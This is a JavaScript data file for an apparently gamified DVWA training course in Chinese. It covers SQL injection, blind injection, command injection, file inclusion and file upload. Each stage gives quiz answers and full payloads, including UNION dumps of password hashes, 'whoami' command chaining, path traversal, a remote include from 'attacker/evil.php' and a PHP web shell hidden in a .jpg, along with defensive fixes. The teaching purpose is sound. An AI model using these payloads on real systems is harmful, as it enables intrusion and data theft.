/* 第一章 · 注入矿洞 */
(function () {
  const S = window.GAME_DATA.stages;

  S.push({
    id: 'sqli',
    no: '01',
    region: 'injection',
    cn: 'SQL 注入',
    en: 'SQL Injection',
    glyph: 'SQL',
    tagline: '让数据库替你翻开整本花名册',
    cwe: 'CWE-89',
    owasp: 'A03:2021 · Injection',
    source: 'vulnerabilities/sqli/source/low.php',
    objective: '从 users 表里取出 5 位矿工的口令哈希。',
    story: '矿洞入口的守卫只认一张字条：SELECT first_name, last_name FROM users WHERE user_id = \'$id\'。它把你的输入当成命令的一部分。今天，你要让这张字条替你把整本花名册念出来。',
    recon: {
      q: '花名册查询把 $id 直接拼进 SQL 字符串。真正的病根是什么？',
      hint: '重点不在输入框，而在“输入去了哪里”。',
      options: [
        '数据库没有设置足够强的登录口令',
        '用户输入被当成 SQL 代码的一部分执行了',
        '前端没有限制输入框的最大长度',
        '网站没有启用 HTTPS 加密传输'
      ],
      answer: 1,
      explain: '拼接让“数据”越过了边界，变成了“代码”。数据库只是忠实地执行了被改写后的语句，HTTPS 与长度限制都改变不了这一点。'
    },
    exploit: {
      kind: 'terminal',
      brief: 'Low 层没有任何过滤。构造一个 id 参数，让查询返回 users 表里的账号与口令哈希。',
      inputLabel: 'id 参数',
      prompt: 'GET /vulnerabilities/sqli/?id=',
      placeholder: '1',
      actionLabel: '发送查询',
      hint: '先用单引号闭合 \'$id\'，再用 UNION SELECT 拼出两列数据，最后用 -- - 注释掉尾部：1\' UNION SELECT user, password FROM users-- -'
    },
    defense: {
      q: '以下哪种写法能从根本上消除这类 SQL 注入？',
      hint: '寻找能让“结构”与“数据”彻底分开的方案。',
      options: [
        '过滤掉所有单引号，并关闭数据库错误回显',
        '把 GET 请求全部改成 POST 请求',
        '使用预处理语句，并把输入作为参数绑定',
        '在 WAF 里加入更多 SQL 关键字黑名单'
      ],
      answer: 2,
      explain: '预处理语句先编译 SQL 结构，再把输入作为纯数据填入占位符；无论输入里有多少引号或关键字，都无法改写语法树。黑名单、改方法、关回显都只是抬高门槛。'
    },
    guide: {
      low: {
        title: 'Low · 信任每一段输入',
        idea: '输入原样拼进 SQL。闭合单引号后，就能用 UNION 追加一条自己的查询。',
        payload: "1' UNION SELECT user, password FROM users-- -",
        code: String.raw`$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
$result = mysqli_query($conn, $query) or die(mysqli_error($conn));`,
        note: 'UNION 要求前后列数一致：原查询返回 2 列，所以后面也补 2 列。-- - 用来注释掉剩余的单引号与分号。'
      },
      medium: {
        title: 'Medium · 转义了，但忘了加引号',
        idea: 'mysqli_real_escape_string() 只能保护被引号包住的字符串。Medium 的查询里 user_id = $id 没有引号，数字上下文可以裸拼关键字。',
        payload: '1 UNION SELECT user, password FROM users-- -',
        code: String.raw`$id = mysqli_real_escape_string($conn, $id);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";`,
        note: '页面换成了下拉框、POST 提交，但请求可以被代理或前端工具修改。转义函数不等于参数化。'
      },
      high: {
        title: 'High · 换了入口，没换拼接',
        idea: '输入先从另一个页面写进 Session，再由本页读出。入口变隐蔽了，拼接依旧存在。',
        payload: "1' UNION SELECT user, password FROM users-- -",
        code: String.raw`$id = $_SESSION['id'];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";`,
        note: 'LIMIT 1 只限制“原查询”返回的行数，并不会阻止 UNION 追加结果。'
      },
      impossible: {
        title: 'Impossible · 让代码与数据分家',
        idea: '先验证类型并转成整数，再交给 PDO 预处理绑定参数。',
        code: String.raw`if (is_numeric($id)) {
    $id = intval($id);
    $data = $db->prepare('SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;');
    $data->bindParam(':id', $id, PDO::PARAM_INT);
    $data->execute();
}`,
        note: '结构先编译、数据后绑定，输入永远只是值。再加最小权限数据库账号，纵深防御就完整了。'
      }
    },
    rune: {
      glyph: '参',
      name: '参数化查询',
      en: 'Prepared Statements',
      principle: 'SQL 结构先编译、参数后绑定，输入无法改写语法树。',
      code: String.raw`$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ?');
$stmt->execute([$id]);`
    }
  });

  S.push({
    id: 'sqli_blind',
    no: '02',
    region: 'injection',
    cn: '盲注',
    en: 'Blind SQL Injection',
    glyph: '盲',
    tagline: '页面沉默时，用真假与时间提问',
    cwe: 'CWE-89',
    owasp: 'A03:2021 · Injection',
    source: 'vulnerabilities/sqli_blind/source/low.php',
    objective: '在没有任何报错回显的情况下，推断数据库类型或版本。',
    story: '守卫学会了闭嘴：不再报错，只回一句“存在”或“缺失”。可它忘了，真假本身也是回答；时间也是。你听不见数据，却能让数据库用停顿回答你。',
    recon: {
      q: '盲注与普通 SQL 注入最大的区别是什么？',
      hint: '想想页面还会“说”什么。',
      options: [
        '盲注只能用来猜登录密码',
        '服务器不回显查询结果或错误，只能靠页面差异或响应时间推断',
        '盲注不需要闭合引号',
        '盲注只能发生在登录表单里'
      ],
      answer: 1,
      explain: '盲注不是另一种输入方式，而是“看不见回显”的注入场景。攻击者把问题改写成真假判断，通过是否存在、状态码或延迟来逐位还原信息。'
    },
    exploit: {
      kind: 'terminal',
      brief: '查询为 SELECT first_name, last_name FROM users WHERE user_id = \'$id\' LIMIT 1。页面只告诉你用户是否存在。构造一个基于时间的 payload，让条件为真时数据库停顿 3 秒。',
      inputLabel: 'id 参数（Cookie）',
      prompt: 'Cookie: id=',
      placeholder: '1',
      actionLabel: '发送请求',
      hint: "闭合引号，用 AND 连接 SLEEP(3)，再用 -- - 注释尾部：1' AND SLEEP(3)-- -"
    },
    defense: {
      q: '隐藏了报错信息之后，哪种措施才是盲注的终极防线？',
      hint: '让输入根本无法变成 SQL 语法。',
      options: [
        '把所有错误信息都替换成 404',
        '对失败请求随机 sleep 几秒',
        '使用参数化查询，并限制数据库账号权限',
        '把参数名从 id 改成 user_id'
      ],
      answer: 2,
      explain: '隐藏报错和随机延迟只能增加推断成本，属于“减噪”而非“修复”。参数化查询从根源上消除注入点；最小权限则限制即便失守后的损失。'
    },
    guide: {
      low: {
        title: 'Low · 用响应时间问问题',
        idea: '没有回显就用时间当信道：条件成立时让数据库 SLEEP，观察响应耗时。',
        payload: "1' AND SLEEP(5)-- -",
        code: String.raw`$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
// 查不到时只返回 404，不回显数据库错误`,
        note: '真实盲注会先用 SUBSTRING()/ASCII() 把问题拆成“第 n 位字符是否大于 m”的真假题，再逐位还原版本号或口令。'
      },
      medium: {
        title: 'Medium · 数字上下文不需要引号',
        idea: '表单改成了下拉框并做转义，但查询里参数没有引号，直接拼 AND SLEEP。',
        payload: '1 AND SLEEP(3)-- -',
        code: String.raw`$id = mysqli_real_escape_string($conn, $id);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";`,
        note: '转义函数在数字上下文里几乎不起作用；下拉框也只是前端限制。'
      },
      high: {
        title: 'High · 把 payload 塞进 Cookie',
        idea: '输入改从 Cookie 的 id 字段读取，页面不再显示报错；注入点仍然是一段带引号的拼接。',
        payload: "1' AND SLEEP(10)-- -",
        code: String.raw`$id = $_COOKIE['id'];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";`,
        note: '改输入来源、限制请求方法都不能改变拼接本质。注意 High 层查不到时还会随机 sleep 干扰计时，需要多次测量取基线。'
      },
      impossible: {
        title: 'Impossible · 参数绑定终止游戏',
        idea: '类型校验后使用 PDO 预处理绑定整数参数，真假问题不再能改变 SQL 结构。',
        code: String.raw`$data = $db->prepare('SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;');
$data->bindParam(':id', $id, PDO::PARAM_INT);
$data->execute();`,
        note: '盲注利用的是“输入能改变逻辑”。参数化后，逻辑不可改变，时间信道与布尔信道一起失效。'
      }
    },
    rune: {
      glyph: '默',
      name: '最小回显原则',
      en: 'Least Information',
      principle: '统一错误提示、关闭调试回显，让攻击者拿不到可推断的差异；但修复仍要靠参数化。',
      code: String.raw`// 统一对外提示，详细错误只写入服务端日志
$logger->warning('login failed', ['user' => $user]);`
    }
  });

  S.push({
    id: 'exec',
    no: '03',
    region: 'injection',
    cn: '命令注入',
    en: 'Command Injection',
    glyph: 'RCE',
    tagline: 'ping 的回声里，藏着整台主机',
    cwe: 'CWE-78',
    owasp: 'A03:2021 · Injection',
    source: 'vulnerabilities/exec/source/low.php',
    objective: '读出 Web 服务在操作系统里的运行用户，以及主机名。',
    story: '矿洞的网络管理员给了你一个 ping 工具：输入 IP，它就把结果原样贴回来。可它调用的是系统 shell，而你的输入会和 ping 拼成同一条命令。',
    recon: {
      q: 'ping 工具为什么会变成“远程命令执行”？',
      hint: '看看 shell_exec() 收到的完整字符串。',
      options: [
        '因为 ping 命令本身存在漏洞',
        '因为用户输入被直接拼进 shell_exec() 的命令字符串',
        '因为服务器没有安装防火墙',
        '因为页面没有使用 HTTPS'
      ],
      answer: 1,
      explain: 'shell_exec(\'ping \' . $target) 把输入交给 shell 解析；分号、&&、管道符都能把一条命令拆成多条，于是 ping 工具变成了伪终端。'
    },
    exploit: {
      kind: 'terminal',
      brief: 'Low 层直接执行 shell_exec(\'ping -c 4 \' . $target)。让服务端在 ping 之后继续执行命令，读出当前用户与主机名。',
      inputLabel: '目标 IP',
      prompt: '$ ping -c 4 ',
      placeholder: '127.0.0.1',
      actionLabel: '执行 ping',
      hint: '用 && 或 ; 追加命令：127.0.0.1 && whoami && hostname'
    },
    defense: {
      q: '既要保留 ping 功能，又要真正防住命令注入，应该怎么做？',
      hint: '输入应当被限制在“它本来应该长什么样”。',
      options: [
        '黑名单过滤 &&、; 和 | 三个符号',
        '改成 POST 提交并加入 CSRF token',
        '严格校验 IPv4 四段格式，并使用 escapeshellarg()/避免拼接 shell',
        '把报错信息隐藏起来'
      ],
      answer: 2,
      explain: 'DVWA 的 Medium 只过滤 && 与 ;，High 过滤更多符号却漏了换行与空格组合。正解是白名单式校验 IP 格式、用参数化执行或转义参数，并让 Web 进程以最小权限运行。'
    },
    guide: {
      low: {
        title: 'Low · 把命令接在 ping 后面',
        idea: 'shell 会把 &&、;、| 等符号当作命令分隔符。输入被拼接后，就能追加任意命令。',
        payload: '127.0.0.1 && whoami && hostname',
        code: String.raw`$target = $_REQUEST['ip'];
$cmd = shell_exec('ping  ' . $target);   // Windows
echo "<pre>{$cmd}</pre>";`,
        note: 'Linux 下常见追加方式：&&（前一条成功再执行）、;（顺序执行）、|（管道）、||（前一条失败才执行）。'
      },
      medium: {
        title: 'Medium · 黑名单漏掉了管道与换行',
        idea: '开发者只删除了 && 和 ;，但 shell 的分隔符远不止两个。',
        payload: '127.0.0.1 | whoami',
        code: String.raw`$substitutions = array('&&' => '', ';' => '');
$target = str_replace(array_keys($substitutions), $substitutions, $target);
$cmd = shell_exec('ping  ' . $target);`,
        note: '还可以用 &（后台执行）、|（管道）、%0a（换行）等；黑名单思维永远在追赶 shell 语法。'
      },
      high: {
        title: 'High · 过滤了符号，漏了空格',
        idea: '列表里过滤了 |、&、;、-、$、括号和反引号，但 '| '（带空格）与 '-' 被替换后可以拼出新的分隔符。',
        payload: '127.0.0.1 |whoami  或  127.0.0.1 | |whoami',
        code: String.raw`$substitutions = array('||'=>'', '&'=>'', ';'=>'', '| '=>'', '-'=>'', '$'=>'', '('=>'', ')'=>'');
$target = str_replace(array_keys($substitutions), $substitutions, trim($_REQUEST['ip']));`,
        note: '因为只过滤带空格的 “| ”，不带空格的 |whoami 仍能执行；另外删掉 “-” 后，像 “| |” 或 “||” 组合也可能在替换后重新拼出分隔符。'
      },
      impossible: {
        title: 'Impossible · 只允许一个合法的 IP',
        idea: '把输入按点拆成四段，逐段验证为数字后才重组执行，并配合 CSRF token。',
        code: String.raw`$octet = explode(".", $target);
if (is_numeric($octet[0]) && is_numeric($octet[1]) &&
    is_numeric($octet[2]) && is_numeric($octet[3]) && sizeof($octet) == 4) {
    $target = $octet[0] . '.' . $octet[1] . '.' . $octet[2] . '.' . $octet[3];
    $cmd = shell_exec('ping  ' . $target);
}`,
        note: '白名单式校验让输入失去 shell 元字符的空间。更稳妥的做法是使用参数化进程 API、避免 shell，并限制运行权限。'
      }
    },
    rune: {
      glyph: '界',
      name: '白名单与安全执行',
      en: 'Allowlist & Safe Exec',
      principle: '先定义“合法输入唯一的样子”，再执行；能不经过 shell 就不经过 shell。',
      code: String.raw`// 用参数数组执行，不经过 shell 拼接
$proc = proc_open(['ping', '-c', '4', $validatedIp], $descriptors, $pipes);`
    }
  });

  S.push({
    id: 'fi',
    no: '04',
    region: 'injection',
    cn: '文件包含',
    en: 'File Inclusion',
    glyph: 'FI',
    tagline: '五句密语，藏在被 include 的页面里',
    cwe: 'CWE-98',
    owasp: 'A03:2021 · Injection',
    source: 'vulnerabilities/fi/source/low.php',
    objective: '只通过文件包含，读出 hackable/flags/fi.php 里的五句名言。',
    story: '档案馆的目录页用 ?page= 决定要展示哪一卷。它没有检查你递来的文件名，于是你的路径可以走出 vulnerabilities/fi，一直走到藏有密语的 hackable/flags/fi.php。',
    recon: {
      q: '文件包含漏洞和“任意文件读取”最关键的区别是什么？',
      hint: '想想 include() 会怎么处理文件里的 PHP 代码。',
      options: [
        '没有区别，只是叫法不同',
        '包含进来的文件会被 PHP 当作代码解析执行，而不只是读取内容',
        '只有远程文件才会触发漏洞',
        '只要文件后缀不是 .php 就不会有风险'
      ],
      answer: 1,
      explain: 'include/require 会把目标文件内容放进当前脚本的执行上下文；如果目标里有 PHP 代码（或能通过上传/日志/流包装器写入代码），就会导致代码执行。'
    },
    exploit: {
      kind: 'terminal',
      brief: 'Low 层直接 include($_GET[\'page\'])。用目录穿越走到 hackable/flags/fi.php，把五句密语读出来。',
      inputLabel: 'page 参数',
      prompt: 'GET /vulnerabilities/fi/?page=',
      placeholder: 'include.php',
      actionLabel: '包含文件',
      hint: '从 vulnerabilities/fi/ 出发，向上两级再进入 hackable/flags/fi.php：../../hackable/flags/fi.php'
    },
    defense: {
      q: '哪种修复方式能彻底关掉文件包含的利用面？',
      hint: '不要让用户直接决定文件名。',
      options: [
        '过滤掉 ../ 和 http:// 字符串',
        '只允许包含 .php 后缀的文件',
        '用固定白名单映射“页面 ID → 服务器上的确切文件”',
        '把 allow_url_include 打开以便调试'
      ],
      answer: 2,
      explain: '过滤可以绕过（单次替换、编码、流包装器、大小写），后缀也无法阻止本地文件或图片中的代码。最稳的是不让用户输入参与路径：用 ID 映射到硬编码文件列表。'
    },
    guide: {
      low: {
        title: 'Low · 直接走出目录',
        idea: '没有任何过滤，page 参数可以带目录穿越或远程 URL。',
        payload: '../../hackable/flags/fi.php',
        code: String.raw`$file = $_GET['page'];
include($file);`,
        note: '相对路径以当前脚本所在目录（vulnerabilities/fi/）为基准。若是远程包含，可传 http://attacker/evil.php（需 allow_url_include=On）。'
      },
      medium: {
        title: 'Medium · 只替换了一次',
        idea: 'str_replace 把 ../ 与 http:// 删掉一轮，但删完后的字符串还会重新拼出危险片段。',
        payload: '....//....//hackable/flags/fi.php',
        code: String.raw`$file = str_replace(array("http://", "https://"), "", $file);
$file = str_replace(array("../", "..\\"), "", $file);
include($file);`,
        note: '....// 被删掉中间的 ../ 后剩下 ../。远程包含可用 hthttp://tp://attacker/evil.php 这类双写绕过，或利用 php://filter、data:// 等流包装器。'
      },
      high: {
        title: 'High · 只检查文件名开头',
        idea: 'fnmatch("file*", $file) 只要求参数以 file 开头；用 file 前缀搭配穿越或 file:// 包装器仍可读到目标。',
        payload: 'file/../../../hackable/flags/fi.php 或 file:///var/www/html/hackable/flags/fi.php',
        code: String.raw`if (!fnmatch("file*", $file) && $file != "include.php") {
    echo "ERROR: File not found!";
    exit;
}
include($file);`,
        note: '具体可用写法取决于部署路径与系统。提示：通配符白名单不是真正的白名单；RFI 若被关闭，还可结合文件上传，让包含指向已上传的图片/文件。'
      },
      impossible: {
        title: 'Impossible · 硬编码允许列表',
        idea: '不允许自由路径，只接受数组里写死的几个文件名。',
        code: String.raw`$configFileNames = ['include.php', 'file1.php', 'file2.php', 'file3.php'];
if (!in_array($file, $configFileNames)) {
    echo "ERROR: File not found!";
    exit;
}`,
        note: '白名单必须比较完整值，而不是前缀/子串/通配符。更现代的做法是模板引擎或路由，完全不让用户传文件名。'
      }
    },
    rune: {
      glyph: '白',
      name: '文件白名单映射',
      en: 'Strict File Allowlist',
      principle: '用固定映射表把页面 ID 映射到确切文件路径，拒绝用户控制的路径片段。',
      code: String.raw`$pages = ['home' => __DIR__ . '/pages/home.php', 'about' => __DIR__ . '/pages/about.php'];
if (!isset($pages[$_GET['page'] ?? 'home'])) { http_response_code(404); exit; }
require $pages[$_GET['page']];`
    }
  });

  S.push({
    id: 'upload',
    no: '05',
    region: 'injection',
    cn: '文件上传',
    en: 'File Upload',
    glyph: 'UP',
    tagline: '把特洛伊木马装进一只 .jpg 里',
    cwe: 'CWE-434',
    owasp: 'A04:2021 · Insecure Design',
    source: 'vulnerabilities/upload/source/high.php',
    objective: '让服务端通过“图片校验”，却把可执行的 PHP 内容留在上传目录里。',
    story: '矿洞驿站只收“头像”。Low 层来者不拒；Medium 层只信浏览器报上来的 MIME；High 层终于学会看后缀和图片头，却仍把原文件原样留在 Web 可访问目录。你要伪造一个“看起来像图片”的木马。',
    recon: {
      q: '为什么“只检查文件后缀和 Content-Type”仍然挡不住上传木马？',
      hint: '这些信息是谁提供的？文件被放到哪里？',
      options: [
        '因为图片文件太大了',
        '因为后缀与 MIME 可由客户端伪造，而且上传目录可被 Web 访问/解析',
        '因为上传功能不应该使用 POST',
        '因为服务器没有启用 HTTPS'
      ],
      answer: 1,
      explain: '文件名、扩展名与 Content-Type 都来自客户端，不能作为信任依据；即使 getimagesize() 通过，只要文件被原样保存在可访问目录，就可能配合文件包含或错误解析执行其中的代码。'
    },
    exploit: {
      kind: 'upload',
      brief: 'High 层检查：后缀必须是 jpg/jpeg/png，Content-Type 必须是 image/jpeg 或 image/png，且 getimagesize() 必须识别成功。组合三个选项，造出一个能上传、并保留 PHP 代码的文件。',
      hint: '后缀选 shell.jpg、Content-Type 选 image/jpeg；内容在 <?php ... ?> 前加图片魔数 GIF89a，让 getimagesize() 认出来。上传后再用文件包含去触发它。',
      filenameOptions: [
        { v: 'avatar.jpg', label: 'avatar.jpg' },
        { v: 'shell.php', label: 'shell.php' },
        { v: 'shell.jpg', label: 'shell.jpg' }
      ],
      mimeOptions: [
        { v: 'image/jpeg', label: 'Content-Type: image/jpeg' },
        { v: 'application/x-php', label: 'Content-Type: application/x-php' },
        { v: 'text/plain', label: 'Content-Type: text/plain' }
      ],
      contentOptions: [
        { v: 'php-only', label: "<?php system($_GET['c']); ?>" },
        { v: 'gif-php', label: "GIF89a<?php system($_GET['c']); ?>" },
        { v: 'plain', label: '这是一张普通文本说明' }
      ]
    },
    defense: {
      q: '哪一种加固组合最接近 DVWA Impossible 的做法？',
      hint: '不仅检查，还要让文件“不再是原来的文件”。',
      options: [
        '只把前端 accept 属性改成 image/*',
        '校验后缀、大小、MIME 与 getimagesize 后，再重编码图片并随机重命名，存到非 Web 执行目录',
        '把上传目录的目录列表关掉',
        '将上传大小限制为 100KB'
      ],
      answer: 1,
      explain: 'Impossible 层同时检查后缀、大小、MIME 与 getimagesize()，随后用 GD 重新编码图片（剥离附加的 PHP 代码与元数据），随机重命名并禁止上传目录执行脚本。'
    },
    guide: {
      low: {
        title: 'Low · 来者不拒',
        idea: '没有任何检查，直接上传一个 PHP 文件到 hackable/uploads/ 并访问它。',
        payload: "shell.php → <?php system($_GET['c']); ?>",
        code: String.raw`$target_path = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
$target_path .= basename($_FILES['uploaded']['name']);
move_uploaded_file($_FILES['uploaded']['tmp_name'], $target_path);`,
        note: '上传成功后访问 /hackable/uploads/shell.php?c=whoami 即可执行系统命令（仅在靶场中演示）。'
      },
      medium: {
        title: 'Medium · 只信客户端报的 MIME',
        idea: '后端检查 $_FILES[\'type\']（来自请求里的 Content-Type），但不检查后缀与内容。用代理或前端工具把文件类型改成 image/jpeg 即可。',
        payload: 'filename="shell.php" + Content-Type: image/jpeg',
        code: String.raw`$uploaded_type = $_FILES['uploaded']['type'];
if (($uploaded_type == "image/jpeg" || $uploaded_type == "image/png") && $uploaded_size < 100000) {
    move_uploaded_file($_FILES['uploaded']['tmp_name'], $target_path);
}`,
        note: 'Medium 绕过的核心是：Content-Type 是请求的一部分，不是服务器的判断。'
      },
      high: {
        title: 'High · 图片头 + 后缀，仍然不够',
        idea: 'High 只允许 jpg/jpeg/png 后缀并调用 getimagesize()，但仍然保留原文件、原后缀。造一个带 GIF89a 文件头（getimagesize 可识别）的 “.jpg”，内容里附带 PHP 代码。',
        payload: 'shell.jpg：GIF89a<?php system($_GET["c"]); ?>',
        code: String.raw`$uploaded_ext = substr($uploaded_name, strrpos($uploaded_name, '.') + 1);
if ((strtolower($uploaded_ext) == "jpg" || strtolower($uploaded_ext) == "jpeg" || strtolower($uploaded_ext) == "png") &&
    ($uploaded_size < 100000) && getimagesize($uploaded_tmp)) {
    move_uploaded_file($uploaded_tmp, $target_path);
}`,
        note: 'High 层单独看并不能直接访问 .jpg 执行；DVWA 的意图是把它和文件包含（FI）组合：include 会解析 .jpg 里的 PHP 代码。真实世界还存在解析漏洞、.htaccess 上传、日志包含等组合链。'
      },
      impossible: {
        title: 'Impossible · 检查一切，再重新编码',
        idea: '先全量校验（后缀、大小、MIME、getimagesize），再用 GD 重编码图片并随机命名，剥离附加代码。',
        code: String.raw`$target_file = md5(uniqid() . $uploaded_name) . '.' . $uploaded_ext;
if (/* 后缀、大小、MIME、getimagesize 全部通过 */) {
    $img = imagecreatefromjpeg($uploaded_tmp);
    imagejpeg($img, $temp_file, 100);   // 重新编码，剥离非图片内容
    rename($temp_file, $target_file);
}`,
        note: '重编码会让附加的 PHP 代码在像素转换中消失。生产环境还应把上传目录放在 Web 根目录之外，或由对象存储 + 独立域名提供静态访问，并禁用脚本执行。'
      }
    },
    rune: {
      glyph: '图',
      name: '重编码与隔离存储',
      en: 'Re-encode & Isolate',
      principle: '不信任客户端提供的文件信息；重编码剥离载荷，随机命名，上传目录不可执行。',
      code: String.raw`// 上传到 Web 根目录之外，仅通过受控下载接口读取
$dest = '/var/app_uploads/' . bin2hex(random_bytes(16)) . '.jpg';
move_uploaded_file($_FILES['uploaded']['tmp_name'], $dest);`
    }
  });
})();
